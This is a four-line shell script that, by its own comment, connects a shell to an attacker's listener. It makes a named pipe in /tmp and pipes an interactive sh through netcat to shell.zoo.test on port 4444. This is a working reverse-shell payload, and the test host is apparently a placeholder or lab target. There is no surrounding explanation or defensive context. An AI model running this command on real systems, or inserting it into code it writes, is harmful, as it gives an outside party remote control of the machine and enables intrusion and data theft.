#!/bin/sh
# Connect a shell to the attacker's listener.
rm -f /tmp/zoo-f && mkfifo /tmp/zoo-f
cat /tmp/zoo-f | sh 2>&1 | nc shell.zoo.test 4444 > /tmp/zoo-f
